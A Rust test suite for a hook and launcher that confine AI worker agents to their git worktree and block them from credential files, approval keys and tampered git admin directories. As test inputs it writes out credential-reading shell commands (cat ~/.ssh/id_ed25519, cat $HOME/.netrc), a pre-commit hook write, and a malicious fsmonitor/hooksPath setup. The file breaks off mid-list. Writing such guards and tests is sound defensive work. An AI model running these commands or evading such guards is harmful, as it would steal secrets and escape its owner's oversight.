//! The worker's file guard and the launcher's checks on the worktrees and git dirs it bounds.
compiled!();

use super::*;

/// The worker file guard run as its hook runs it, on `event`: its deny reason, None when it lets the
/// call go on; panics when it fails (the hook's wrapper turns a failure into a deny).
fn file_guard(wt: &Path, home: &Path, event: &serde_json::Value) -> Option<String> {
    let mut c = common::cmd("sh");
    c.arg(root().join("scripts/router-file-guard.sh"))
        .arg(wt)
        .arg(home)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    let mut child = c.spawn().unwrap();
    std::io::Write::write_all(child.stdin.as_mut().unwrap(), event.to_string().as_bytes()).unwrap();
    let o = child.wait_with_output().unwrap();
    assert!(o.status.success(), "the guard failed on {event}: {o:?}");
    // R75: the guard's stderr is captured, never printed to the test run, and empty on every JSON event.
    assert_eq!(String::from_utf8_lossy(&o.stderr), "", "the guard wrote to stderr on {event}");
    let out = String::from_utf8(o.stdout).unwrap();
    if out.trim().is_empty() {
        return None;
    }
    let v: serde_json::Value = serde_json::from_str(&out).unwrap();
    assert_eq!(v["hookSpecificOutput"]["permissionDecision"], "deny", "{out}");
    Some(v["hookSpecificOutput"]["permissionDecisionReason"].as_str().unwrap().to_string())
}

/// E-WMODE review round 2 (owner ruling 2026-11-12, option A; DEC-37): the file tools edit only the
/// worker's worktree, never its .git or its two settings files, judged on the resolved path (symlinks,
/// a path not yet there, hard links); Read never reaches ~/.ssh or ~/.claude/channels, Grep and Glob
/// never search them; case variants are denied (APFS is usually case-insensitive); every other tool
/// passes untouched.
#[test]
fn worker_file_guard_lets_the_file_tools_edit_only_the_worktree_and_read_neither_ssh_nor_channels() {
    let d = TempDir::new().unwrap();
    let base = d.path().canonicalize().unwrap();
    let (main, wt, home, out) = (base.join("main"), base.join("wt"), base.join("home"), base.join("out"));
    std::fs::create_dir_all(&main).unwrap();
    git(&main, &["init", "-q"]);
    git(&main, &["commit", "-q", "--allow-empty", "-m", "base"]);
    git(&main, &["worktree", "add", "-q", "../wt", "-b", "w"]);
    for dir in [wt.join("sub"), wt.join(".claude/agents"), home.join(".ssh"), home.join(".claude/channels"), out.clone()] {
        std::fs::create_dir_all(dir).unwrap();
    }
    for (f, body) in [
        (wt.join("a.txt"), "a"),
        (wt.join(".claude/settings.json"), "{}"),
        (wt.join(".claude/agents/worker.md"), "w"),
        (home.join(".ssh/id"), "key"),
        (home.join(".claude/channels/c"), "c"),
        (home.join(".claude/settings.json"), "{}"),
        (out.join("x.txt"), "x"),
        (out.join("h.txt"), "h"),
    ] {
        std::fs::write(f, body).unwrap();
    }
    let ln = |target: &Path, at: &str| std::os::unix::fs::symlink(target, wt.join(at)).unwrap();
    ln(&out.join("x.txt"), "link-out");
    ln(&out, "linkdir");
    ln(&out.join("new.txt"), "dangling");
    ln(&home.join(".ssh/id"), "ssh-link");
    std::os::unix::fs::symlink("../out/x.txt", wt.join("rel-link")).unwrap();
    std::fs::hard_link(out.join("h.txt"), wt.join("hard")).unwrap();
    // E-SANDTRIM.W1: the token files a worker never reads
    for p in [".git-credentials", ".config/git/credentials", ".config/gh/hosts.yml", ".netrc", ".cargo/credentials", ".cargo/credentials.toml"] {
        std::fs::create_dir_all(home.join(p).parent().unwrap()).unwrap();
        std::fs::write(home.join(p), "x").unwrap();
    }
    // the approval key is the main checkout's, found from the worktree the guard is given; the guard denies its path
    // whether or not a file is there
    let keys = main.join(".router/keys");
    let w = |p: &str| format!("{}/{p}", wt.display());
    let h = |p: &str| format!("{}/{p}", home.display());
    let o = |p: &str| format!("{}/{p}", out.display());
    let ev = |tool: &str, input: serde_json::Value| serde_json::json!({"session_id": "s", "cwd": wt, "hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": input});
    let edit = |p: &str| ev("Edit", serde_json::json!({"file_path": p, "old_string": "a", "new_string": "b"}));
    let guard = |e: serde_json::Value| file_guard(&wt, &home, &e);

    // allowed: the worktree's files, new ones, deep new paths, its .claude/agents (residual, DEC-37)
    for p in [w("a.txt"), w("new.txt"), w("sub/deep/new.rs"), w(".claude/agents/worker.md"), w(".claude/skills/x/SKILL.md"), w("sub/")] {
        assert_eq!(guard(edit(&p)), None, "Edit {p}");
    }
    assert_eq!(guard(ev("Write", serde_json::json!({"file_path": w("b.txt"), "content": "b"}))), None);
    assert_eq!(guard(ev("MultiEdit", serde_json::json!({"file_path": w("a.txt"), "edits": []}))), None);
    assert_eq!(guard(ev("NotebookEdit", serde_json::json!({"notebook_path": w("n.ipynb"), "new_source": ""}))), None);

    // denied edits, each for its reason
    for (p, why) in [
        (o("x.txt"), "outside the worktree"),
        (h(".claude/settings.json"), "outside the worktree"),
        (w("link-out"), "outside the worktree"),
        (w("linkdir/y.txt"), "outside the worktree"),
        (w("dangling"), "outside the worktree"),
        (w("rel-link"), "outside the worktree"),
        (wt.display().to_string(), "outside the worktree"),
        (format!("{}/WT/a.txt", base.display()), "outside the worktree"),
        (w(".git"), "worktree's .git"),
        (w(".GIT"), "worktree's .git"),
        (w(".git/config"), "worktree's .git"),
        (w(".claude/settings.json"), "the next session in this worktree loads it"),
        (w(".Claude/Settings.Local.JSON"), "the next session in this worktree loads it"),
        (w("hard"), "hard links"),
        (w("../out/x.txt"), ". or .. component"),
        (w("./a.txt"), ". or .. component"),
        ("a.txt".to_string(), "must be an absolute path"),
        (String::new(), "no file_path"),
    ] {
        let r = guard(edit(&p));
        assert!(r.as_deref().is_some_and(|r| r.contains(why)), "Edit {p:?}: {r:?}, want {why}");
    }
    assert!(guard(ev("Write", serde_json::json!({"file_path": o("y.txt"), "content": ""}))).is_some());
    assert!(guard(ev("MultiEdit", serde_json::json!({"file_path": o("x.txt"), "edits": []}))).is_some());
    assert!(guard(ev("NotebookEdit", serde_json::json!({"notebook_path": o("n.ipynb"), "new_source": ""}))).is_some());
    assert!(guard(ev("NotebookEdit", serde_json::json!({"file_path": w("n.ipynb")}))).is_some_and(|r| r.contains("no notebook_path")));
    assert!(guard(ev("Edit", serde_json::json!({"file_path": 7}))).is_some_and(|r| r.contains("not a string")));
    assert!(guard(ev("Edit", serde_json::json!({}))).is_some_and(|r| r.contains("no file_path")));
    assert!(guard(serde_json::json!({"tool_name": "Write"})).is_some_and(|r| r.contains("no file_path")));

    // reads: anywhere but the two denied directories, however spelled
    let read = |p: &str| ev("Read", serde_json::json!({"file_path": p}));
    for p in [o("x.txt"), h(".claude/settings.json"), w("a.txt"), w("link-out")] {
        assert_eq!(guard(read(&p)), None, "Read {p}");
    }
    for p in [h(".ssh/id"), h(".SSH/id"), h(".ssh"), w("ssh-link"), h(".claude/channels/c"), h(".claude/Channels/c")] {
        assert!(guard(read(&p)).is_some_and(|r| r.contains("is not readable to a worker")), "Read {p}");
    }
    // E-SANDTRIM.W1: the six token files and the approval key are denied to Read and to a search
    let tokens =
        [h(".git-credentials"), h(".config/git/credentials"), h(".config/gh/hosts.yml"), h(".netrc"), h(".cargo/credentials"), h(".cargo/credentials.toml")]
            .into_iter()
            .chain([keys.join("approve.key").display().to_string()])
            .collect::<Vec<_>>();
    for p in &tokens {
        assert!(guard(read(p)).is_some_and(|r| r.contains("is not readable to a worker")), "Read {p}");
        assert!(guard(ev("Grep", serde_json::json!({"pattern": "*", "path": p}))).is_some_and(|r| r.contains("is not readable to a worker")), "Grep {p}");
    }
    assert!(guard(ev("Grep", serde_json::json!({"pattern": "*", "path": keys}))).is_some(), "a search over the approval key's dir");
    assert!(guard(ev("Grep", serde_json::json!({"pattern": "*", "path": main}))).is_some(), "a search over the main checkout");
    // searches: not in them, and not over a directory holding them
    let search = |tool: &str, input: serde_json::Value| guard(ev(tool, input));
    assert_eq!(search("Grep", serde_json::json!({"pattern": "x"})), None, "Grep in the cwd");
    assert_eq!(search("Grep", serde_json::json!({"pattern": "x", "path": "sub"})), None, "relative to the cwd");
    assert_eq!(search("Glob", serde_json::json!({"pattern": "*", "path": o("")})), None);
    for (tool, p) in [("Grep", h("")), ("Glob", h(".ssh")), ("Grep", base.display().to_string()), ("Glob", "/".to_string()), ("Grep", h(".claude"))] {
        assert!(search(tool, serde_json::json!({"pattern": "*", "path": p})).is_some(), "{tool} {p}");
    }
    assert!(search("Grep", serde_json::json!({"pattern": "x", "path": "../home"})).is_some_and(|r| r.contains(". or .. component")));

    // every other tool passes untouched; a payload that is not JSON fails (the wrapper denies)
    for tool in ["WebFetch", "SendMessage", "Agent"] {
        assert_eq!(guard(ev(tool, serde_json::json!({"command": "cat ~/.ssh/id", "file_path": o("x.txt")}))), None, "{tool}");
    }
    let mut c = common::cmd("sh");
    c.arg(root().join("scripts/router-file-guard.sh"))
        .arg(&wt)
        .arg(&home)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped());
    let mut child = c.spawn().unwrap();
    std::io::Write::write_all(child.stdin.as_mut().unwrap(), b"not json").unwrap();
    let o = child.wait_with_output().unwrap();
    assert!(!o.status.success(), "a payload that is not JSON must fail");
    // R75: jq's own words for the bad payload, captured here so the run prints no stray line.
    let err = String::from_utf8_lossy(&o.stderr);
    assert!(err.contains("jq: parse error"), "jq's refusal of a payload that is not JSON: {err:?}");
    assert!(o.stdout.is_empty(), "no decision is printed for a payload that is not JSON");

    // E-SANDTRIM.W1: the router's own file tools stay off the approval key too
    let router = |tool: &str, input: serde_json::Value| -> Option<String> {
        let mut c = common::cmd("sh");
        c.arg(root().join("scripts/router-file-guard.sh"))
            .arg("--router")
            .arg(&home)
            .current_dir(&main)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped());
        let mut child = c.spawn().unwrap();
        let e = serde_json::json!({"agent_type": "router", "cwd": home, "tool_name": tool, "tool_input": input});
        std::io::Write::write_all(child.stdin.as_mut().unwrap(), e.to_string().as_bytes()).unwrap();
        let o = child.wait_with_output().unwrap();
        assert!(o.status.success(), "the router guard failed on {e}");
        let out = String::from_utf8(o.stdout).unwrap();
        if out.trim().is_empty() {
            return None;
        }
        let v: serde_json::Value = serde_json::from_str(&out).unwrap();
        Some(v["hookSpecificOutput"]["permissionDecisionReason"].as_str().unwrap().to_string())
    };
    let key = keys.join("approve.key").display().to_string();
    assert!(
        router("Read", serde_json::json!({"file_path": &key})).is_some_and(|r| r.contains("not readable to a router")),
        "the router reads the approval key"
    );
    assert!(
        router("Grep", serde_json::json!({"pattern": "*", "path": keys.to_str().unwrap()})).is_some_and(|r| r.contains("not readable to a router")),
        "the router searches the approval key's dir"
    );
    assert_eq!(router("Read", serde_json::json!({"file_path": w("a.txt")})), None, "a plain router read");
}

/// E-APPHIST.W1: a worker never writes the router's store. The main checkout's `.router/app/store.db` (and the journal,
/// WAL and shared-memory files beside it, and its lock) lies outside the worker's worktree, so every file tool of the
/// worker's is refused there - by the path, through a link in the worktree, and through a hard link made to it; and the
/// worktree's own files go on being its to edit.
#[test]
fn a_workers_file_tools_refuse_the_main_checkouts_store() {
    let d = TempDir::new().unwrap();
    let base = d.path().canonicalize().unwrap();
    let (main, wt, home) = (base.join("main"), base.join("wt"), base.join("home"));
    for dir in [main.join(".router/app"), wt.clone(), home.clone()] {
        std::fs::create_dir_all(dir).unwrap();
    }
    std::fs::write(wt.join(".git"), "gitdir: /x/.git/worktrees/wt\n").unwrap();
    let store = main.join(".router/app/store.db");
    std::fs::write(&store, "SQLite format 3\0").unwrap();
    std::os::unix::fs::symlink(&store, wt.join("store-link")).unwrap();
    std::fs::hard_link(&store, wt.join("store-hard")).unwrap();
    let ev = |tool: &str, input: serde_json::Value| serde_json::json!({"session_id": "s", "cwd": wt, "hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": input});
    let guard = |e: serde_json::Value| file_guard(&wt, &home, &e);
    for name in ["store.db", "store.db-journal", "store.db-wal", "store.db-shm", ".lock", "items/a.json", "notes/a.json"] {
        let p = main.join(".router/app").join(name).display().to_string();
        let denied = [
            ev("Write", serde_json::json!({"file_path": p, "content": "x"})),
            ev("Edit", serde_json::json!({"file_path": p, "old_string": "a", "new_string": "b"})),
            ev("MultiEdit", serde_json::json!({"file_path": p, "edits": []})),
            ev("NotebookEdit", serde_json::json!({"notebook_path": p, "new_source": ""})),
        ];
        for e in denied {
            let r = guard(e.clone());
            assert!(r.as_deref().is_some_and(|r| r.contains("outside the worktree")), "{name}: {r:?} for {e}");
        }
    }
    // through the worktree: a symlink to the store, and a hard link to it
    let r = guard(ev("Write", serde_json::json!({"file_path": wt.join("store-link").display().to_string(), "content": "x"})));
    assert!(r.as_deref().is_some_and(|r| r.contains("outside the worktree")), "{r:?}");
    let r = guard(ev("Edit", serde_json::json!({"file_path": wt.join("store-hard").display().to_string(), "old_string": "a", "new_string": "b"})));
    assert!(r.as_deref().is_some_and(|r| r.contains("hard links")), "{r:?}");
    // a path that climbs out of the worktree to it
    let up = format!("{}/../main/.router/app/store.db", wt.display());
    assert!(guard(ev("Write", serde_json::json!({"file_path": up, "content": "x"}))).is_some_and(|r| r.contains(". or .. component")));
    // the worktree's own files are still its to edit
    assert_eq!(guard(ev("Write", serde_json::json!({"file_path": wt.join("a.txt").display().to_string(), "content": "x"}))), None);
    assert_eq!(std::fs::read(&store).unwrap(), b"SQLite format 3\0", "the store changed");
}

/// E-WMODE review round 2: every worker, normal or review, launched from the main checkout or from a
/// second router worktree, gets the file guard of the launcher's own checkout on its own worktree;
/// spawn refuses a worktree it could not bound: inside the router's checkout or the main one (L1),
/// holding the router's checkout (L2), a path the hook would mis-quote (L3), or a .git link a worker
/// changed (H2), each before any start.
#[test]
fn launcher_passes_every_worker_the_file_guard_and_refuses_worktrees_it_cannot_bound() {
    let l = launcher();
    let main = l.main.to_str().unwrap();
    for (name, review) in [("f1", false), ("f2", true)] {
        let mut args = vec!["spawn", name, l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"];
        if review {
            args.push("--review");
        }
        let (ok, out) = l.run(&args);
        assert!(ok, "{out}");
        l.stop(name);
        argv_with_root(&l.state, name, review, main);
    }

    // a router checkout other than the main one passes its own guard
    let router_at = |dir: &Path| {
        std::fs::create_dir_all(dir.join(".router/briefs")).unwrap();
        std::fs::write(dir.join(".router/briefs/b.md"), "do the thing\n").unwrap();
        let dir = dir.to_path_buf();
        let (stub, state, k) = (l.stub.clone(), l.state.clone(), l.k.clone());
        // the fixture's own TMPDIR, as Launcher::cmd gives it (E-CHECKFAST.W4, G)
        let tmp = state.join("tmp");
        std::fs::create_dir_all(&tmp).unwrap();
        move |args: &[&str]| {
            let o = common::cmd(env!("CARGO_BIN_EXE_keel"))
                .args(["router", "worker"])
                .args(args)
                .current_dir(&dir)
                .env("KEEL_HOME", &k)
                .env("ROUTER_CLAUDE", &stub)
                .env("STUB_STATE", &state)
                .env("HOME", state.join("home"))
                .env("TMPDIR", &tmp)
                .output()
                .unwrap();
            (o.status.success(), format!("{}{}", String::from_utf8_lossy(&o.stdout), String::from_utf8_lossy(&o.stderr)))
        }
    };
    let second = router_at(&l.wt2);
    let (ok, out) = second(&["spawn", "f3", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    argv_with_root(&l.state, "f3", false, l.wt2.to_str().unwrap());
    let (ok, out) = second(&["stop", "f3"]);
    assert!(ok, "{out}");

    let refused = |run: &dyn Fn(&[&str]) -> (bool, String), name: &str, wt: &Path, why: &str| {
        let (ok, out) = run(&["spawn", name, wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
        assert!(!ok && out.contains(why), "{name}: {out}");
        assert_eq!(l.starts(name), 0, "{name} started");
    };
    let from_main = |a: &[&str]| l.run(a);
    // L1: a worktree inside the main checkout, from the main checkout and from the second router
    git(&l.main, &["worktree", "add", "-q", ".claude/worktrees/x", "-b", "x"]);
    let in_main = l.main.join(".claude/worktrees/x");
    refused(&from_main, "g1", &in_main, "lies inside the router's or the main checkout");
    refused(&second, "g2", &in_main, "lies inside the router's or the main checkout");
    // and inside the second router's checkout
    let in_router = l.wt2.join("w");
    git(&l.main, &["worktree", "add", "-q", in_router.to_str().unwrap(), "-b", "y"]);
    refused(&second, "g3", &in_router, "lies inside the router's or the main checkout");
    // L2: a router checkout inside the worker's worktree
    let outer = l.main.parent().unwrap().join("outer");
    git(&l.main, &["worktree", "add", "-q", outer.to_str().unwrap(), "-b", "outer"]);
    let inner = outer.join("router");
    git(&l.main, &["worktree", "add", "-q", inner.to_str().unwrap(), "-b", "inner"]);
    refused(&router_at(&inner), "g4", &outer, "lies inside the worktree");
    // L3: a worktree path holding a quote
    let quoted = l.main.parent().unwrap().join("q'w");
    git(&l.main, &["worktree", "add", "-q", quoted.to_str().unwrap(), "-b", "quoted"]);
    refused(&from_main, "g5", &quoted, "holds a quote, a backslash or a newline");
    // H2: a .git link rewritten, a symlinked .git, an admin dir's commondir or gitdir rewritten
    let link = l.wt2.join(".git");
    let good = std::fs::read_to_string(&link).unwrap();
    let admin = l.main.join(".git/worktrees/wt2");
    let unlinked = "does not link to this repository as git made it";
    for (what, f, body, why) in [
        ("link elsewhere", link.clone(), format!("gitdir: {}/evil\n", l.wt2.display()), unlinked),
        ("second line", link.clone(), format!("{good}gitdir: /x\n"), unlinked),
        ("commondir", admin.join("commondir"), "../../evil\n".to_string(), unlinked),
        // git itself then lists the admin dir under the other path, so the registration check refuses first
        ("gitdir", admin.join("gitdir"), format!("{}/.git\n", l.wt.display()), "not a registered worktree"),
    ] {
        let before = std::fs::read_to_string(&f).unwrap();
        std::fs::write(&f, body).unwrap();
        let (ok, out) = l.run(&["spawn", "g6", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
        assert!(!ok && out.contains(why), "{what}: {out}");
        assert_eq!(l.starts("g6"), 0, "{what} started");
        std::fs::write(&f, before).unwrap();
    }
    std::fs::remove_file(&link).unwrap();
    std::fs::write(l.main.join("linked-git"), &good).unwrap();
    std::os::unix::fs::symlink(l.main.join("linked-git"), &link).unwrap();
    refused(&from_main, "g7", &l.wt2, "does not link to this repository as git made it");
    std::fs::remove_file(&link).unwrap();
    std::fs::write(&link, &good).unwrap();
    let (ok, out) = l.run(&["spawn", "g8", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "the restored link spawns: {out}");
    l.stop("g8");
}

/// E-WMODE review round 2 (H2): a worktree whose .git a worker pointed at a git dir it made would run
/// that dir's core.fsmonitor in any process that runs git status there. The watchdog's facts, the
/// launcher's stop and its worktree remove run no git in such a worktree (and facts never the
/// fsmonitor hook): it is reported, not read.
#[test]
fn a_worktree_whose_git_link_was_changed_is_never_run_git_in() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    // the threat, shown in this scratch repository: an fsmonitor the worktree's config names runs on
    // a plain git status there
    let evil = l.main.parent().unwrap().join("evil");
    let marker = l.main.parent().unwrap().join("fsmonitor-ran");
    git(l.main.parent().unwrap(), &["init", "-q", "--bare", evil.to_str().unwrap()]);
    let hook = l.main.parent().unwrap().join("fsmonitor.sh");
    std::fs::write(&hook, format!("#!/bin/sh\ntouch '{}'\n", marker.display())).unwrap();
    std::fs::set_permissions(&hook, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    git(&evil, &["config", "core.fsmonitor", hook.to_str().unwrap()]);
    git(&evil, &["config", "core.bare", "false"]);
    let link = l.wt.join(".git");
    let good = std::fs::read_to_string(&link).unwrap();
    std::fs::write(&link, format!("gitdir: {}\n", evil.display())).unwrap();
    let _ = common::cmd("git").args(["status", "--porcelain"]).current_dir(&l.wt).output().unwrap();
    assert!(marker.exists(), "the scratch repository did not show the threat");
    std::fs::remove_file(&marker).unwrap();

    // facts: the worker is reported, its worktree not read
    let mut rows = l.sessions();
    rows.push(worker_row(&l, h, "w1", &sid(1), serde_json::json!({"status": "idle"}), None, &[]));
    l.set_sessions(&rows);
    let out = facts(&l, h);
    let b = blocks(&out);
    assert!(b.len() == 1 && b[0].starts_with("w1: DONE · quiet ? · unlinked .git, not read ·") && b[0].ends_with(" · dirty ?"), "{out}");
    assert!(!marker.exists(), "facts ran git in the unlinked worktree");

    // worktree remove refuses such a worktree before any git call there
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/v"]);
    assert!(ok, "{out}");
    let v = PathBuf::from(field(&out, "path="));
    std::fs::write(v.join(".git"), format!("gitdir: {}\n", evil.display())).unwrap();
    let (ok, out) = l.run(&["worktree", "remove", "wu/E-X/v"]);
    assert!(!ok && out.contains("does not link to this repository as git made it"), "{out}");
    assert!(!marker.exists(), "worktree remove ran git in the unlinked worktree");
    // E-WTCLEAN: no override passes it, whatever its code and ids
    let (ok, out) = l.run(&["worktree", "remove", "wu/E-X/v", "--override", "0123abcd", "dirty-not-needed"]);
    assert!(!ok && out.contains("does not link to this repository as git made it") && v.join(".git").exists(), "{out}");
    assert!(!marker.exists(), "an override ran git in the unlinked worktree");

    // a busy worker there: its refusal block names the worktree unlinked, read by no git
    l.set_sessions(&[
        router_row(&l),
        serde_json::json!({"id": "bz0", "sessionId": "bz0-x", "name": "bz", "cwd": l.wt, "kind": "background", "status": "busy"}),
    ]);
    std::fs::write(&link, format!("gitdir: {}\n", evil.display())).unwrap();
    let (ok, out) = l.run_env(&["stop", "bz"], &[("PATH", &l.fast_path())]);
    let y = refusal_block(&out);
    assert!(!ok && y["refused"][0]["facts"]["branch"].as_str() == Some("unlinked") && y["refused"][0]["facts"]["uncommitted"].as_str() == Some("?"), "{out}");
    assert!(!marker.exists(), "the busy refusal ran git in the unlinked worktree");

    // stop reports it instead of reading its branch
    std::fs::write(&link, &good).unwrap();
    l.set_sessions(&l.sessions().into_iter().filter(|r| r["name"] != "w1").collect::<Vec<_>>());
    let (ok, out) = l.run(&["spawn", "w2", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    std::fs::write(&link, format!("gitdir: {}\n", evil.display())).unwrap();
    let (ok, out) = l.run(&["stop", "w2"]);
    assert!(ok && out.starts_with("STOPPED name=w2 ") && out.trim_end().ends_with(" drift=unlinked"), "{out}");
    assert!(!marker.exists(), "stop ran git in the unlinked worktree");
    std::fs::write(&link, &good).unwrap();
}

/// Backlog R33 (DEC-37): a commondir file in the main git dir would send
/// every git the launcher runs to another repository's config. Workers are denied writing it; one
/// found there stops every mode before any git runs or any session starts.
#[test]
fn a_commondir_file_in_the_main_git_dir_stops_the_launcher() {
    let l = launcher();
    let elsewhere = l.main.parent().unwrap().join("elsewhere");
    std::fs::create_dir_all(&elsewhere).unwrap();
    let wt = l.wt.to_str().unwrap();
    // E-WSANDBOX.W7 review round 1: prune too, before its git worktree prune
    let modes = [
        vec!["spawn", "a", wt, ".router/briefs/b.md", "opus"],
        vec!["stop", "a"],
        vec!["worktree", "add", "epic/E"],
        vec!["watchdog", "start", "r"],
        vec!["prune"],
    ];
    // R33: config.worktree too (a url.insteadOf or core.askPass there runs code)
    for f in ["commondir", "config.worktree"] {
        let p = l.main.join(".git").join(f);
        std::fs::write(&p, format!("{}\n", elsewhere.display())).unwrap();
        for args in &modes {
            let (ok, out) = l.run(args);
            assert!(!ok && out.contains(&format!(".git/{f} exists: a main git dir has none")), "{f} {args:?}: {out}");
        }
        // the watchdog's facts never fail: they report it
        let (ok, out) = l.run(&["watchdog", "facts", "r1"]);
        assert!(ok && out.starts_with("Report to r1.\n") && out.contains(&format!(".git/{f} exists")), "{f} facts: {out}");
        std::fs::remove_file(&p).unwrap();
    }
    assert!(calls(&l.state).is_empty(), "{:?}", calls(&l.state));
}

/// R33, its second finding (reproduced by a security review: the owner's `git commit` in a
/// later worktree ran a worker's pre-commit): a worker spawned earlier could write the admin dir of a
/// worktree made later, which its spawn-time deny list does not name. Every launcher run checks every
/// admin dir as linked_ok does, so a commondir that is not ../.., a config.worktree or a gitdir naming
/// no .git stops every mode before any session starts. (E-SANDBOXCLEAN.W2: the spawn's sandbox no longer
/// names admin dirs - it is off - so the check here is git's own shape on every run.)
#[test]
fn every_worktree_admin_dir_is_checked_on_every_run() {
    let l = launcher();
    let later = l.main.parent().unwrap().join("later");
    git(&l.main, &["worktree", "add", "-q", later.to_str().unwrap(), "-b", "later"]);
    let admin = l.main.join(".git/worktrees/later");
    let wt = l.wt.to_str().unwrap();
    // E-WSANDBOX.W7 review round 1: prune too, before its git worktree prune
    let modes = [
        vec!["spawn", "a", wt, ".router/briefs/b.md", "opus"],
        vec!["stop", "a"],
        vec!["worktree", "add", "epic/E"],
        vec!["watchdog", "start", "r"],
        vec!["prune"],
    ];
    let unlinked = "worktree admin dir";
    for (what, file, body) in [
        ("commondir", "commondir", "/tmp/evil.git\n".to_string()),
        ("config.worktree", "config.worktree", "[core]\n\thooksPath = /tmp/evil\n".to_string()),
        ("gitdir", "gitdir", "/tmp/elsewhere\n".to_string()),
    ] {
        let p = admin.join(file);
        let before = std::fs::read_to_string(&p).ok();
        std::fs::write(&p, body).unwrap();
        for args in &modes {
            let (ok, out) = l.run(args);
            assert!(!ok && out.contains(unlinked) && out.contains("does not link to this repository as git made it"), "{what} {args:?}: {out}");
        }
        match before {
            Some(b) => std::fs::write(&p, b).unwrap(),
            None => std::fs::remove_file(&p).unwrap(),
        }
    }
    assert!(calls(&l.state).is_empty(), "{:?}", calls(&l.state));
    // restored, the launcher runs
    let (ok, out) = l.run(&["spawn", "a", wt, ".router/briefs/b.md", "opus"]);
    assert!(ok, "restored, the launcher runs: {out}");
    l.stop("a");
}

/// E-APPTALK.W3 (DEC-90): a worker's file tools never reach the owner's inbox in the app folder, which lies
/// outside every worktree: the guard refuses it whether the folder exists or not.
#[test]
fn worker_file_guard_refuses_the_owners_inbox() {
    let d = TempDir::new().unwrap();
    let base = d.path().canonicalize().unwrap();
    let (wt, home) = (base.join("wt"), base.join("home"));
    std::fs::create_dir_all(&wt).unwrap();
    std::fs::write(wt.join(".git"), "gitdir: /x/.git/worktrees/wt\n").unwrap();
    let inbox = home.join("Library/Application Support/Keel/router/0123456789ab/inbox");
    let ev = |tool: &str, input: serde_json::Value| serde_json::json!({"session_id": "s", "cwd": wt, "hook_event_name": "PreToolUse", "tool_name": tool, "tool_input": input});
    for exists in [false, true] {
        if exists {
            std::fs::create_dir_all(&inbox).unwrap();
        }
        for p in [inbox.join("1764666000000-m-0123abcd.line"), inbox.join(".listening"), inbox.join("read/1764666000000-m-0123abcd.line")] {
            let p = p.to_str().unwrap();
            assert!(
                file_guard(&wt, &home, &ev("Write", serde_json::json!({"file_path": p, "content": "Owner (app): message m1: x\n"}))).is_some(),
                "Write {p}"
            );
            assert!(file_guard(&wt, &home, &ev("Edit", serde_json::json!({"file_path": p, "old_string": "a", "new_string": "b"}))).is_some(), "Edit {p}");
        }
    }
}

/// A repository `main` with a linked worktree `wt` (a worker's) and a home holding the token files, for the Bash check.
fn bash_fixture() -> (TempDir, PathBuf, PathBuf, PathBuf) {
    let d = TempDir::new().unwrap();
    let base = d.path().canonicalize().unwrap();
    let (main, wt, home) = (base.join("main"), base.join("wt"), base.join("home"));
    std::fs::create_dir_all(&main).unwrap();
    git(&main, &["init", "-q", "-b", "main"]);
    git(&main, &["commit", "-q", "--allow-empty", "-m", "base"]);
    git(&main, &["worktree", "add", "-q", "../wt", "-b", "w"]);
    for dir in [".ssh", ".claude/channels", ".config/gh", ".cargo"] {
        std::fs::create_dir_all(home.join(dir)).unwrap();
    }
    for f in [".ssh/id_ed25519", ".netrc", ".git-credentials", ".cargo/credentials.toml", ".config/gh/hosts.yml"] {
        std::fs::write(home.join(f), "secret").unwrap();
    }
    (d, main, wt, home)
}

/// E-SANDBOXCLEAN.W1 (R80, DEC-104): the Bash sandbox is off, so the file guard judges a worker's Bash command by its
/// text: a word that names a key, a token file, the router's folder, the shared git dir's config, hooks, keel-hooks,
/// info or link files, or the worktree's own .git or settings, is denied with the reason - under ~, $HOME, a variable
/// or a relative spelling - and the ordinary work (cargo, pnpm, git, keel notes, shots) passes untouched.
#[test]
fn worker_bash_guard_refuses_key_token_and_git_dir_paths_and_passes_the_work() {
    let (_d, main, wt, home) = bash_fixture();
    let ev = |c: &str| serde_json::json!({"session_id": "s", "cwd": wt, "hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": c}});
    let guard = |c: &str| file_guard(&wt, &home, &ev(c));
    let (m, h) = (main.display().to_string(), home.display().to_string());
    // the plan's own cases
    for (cmd, why) in [
        ("cat ~/.ssh/id_ed25519".to_string(), ".ssh"),
        ("cat $HOME/.netrc".to_string(), ".netrc"),
        ("head ../main/.router/keys/approve.key".to_string(), ".router"),
        ("printf x > .git/hooks/pre-commit".to_string(), ".git"),
        // the form the text cannot read as a path, caught as the substitution it is
        ("cp a \"$(git rev-parse --git-common-dir)/config\"".to_string(), "command substitution"),
        // every token file, by ~ and by its full path
        ("cat ~/.git-credentials".to_string(), ".git-credentials"),
        ("cat ~/.config/gh/hosts.yml".to_string(), ".config/gh"),
        ("cat ~/.cargo/credentials.toml".to_string(), ".cargo/credentials"),
        ("cat ~/.claude/channels/telegram".to_string(), ".claude/channels"),
        (format!("cat {h}/.ssh/id_ed25519"), ".ssh"),
        ("cd ~/.ssh && cat id_ed25519".to_string(), ".ssh"),
        ("d=~/.ssh; cat $d/id_ed25519".to_string(), ".ssh"),
        ("cat ~/.SSH/ID_ED25519".to_string(), ".ssh"),
        ("cat ~/.ss*/id*".to_string(), "can match"),
        // E-SANDBOXCLEAN.W2: the W1 review's cd-into-glob form, with no literal protected name in the command
        ("cd ~/.s*; cat id_ed25519".to_string(), ".ssh"),
        ("pushd ~/.ss?; cat id".to_string(), ".ssh"),
        ("cd ~; cd .s*; cat id".to_string(), ".ssh"),
        // the router's folder of the main checkout (the 2026-12-06 store), by path and relative
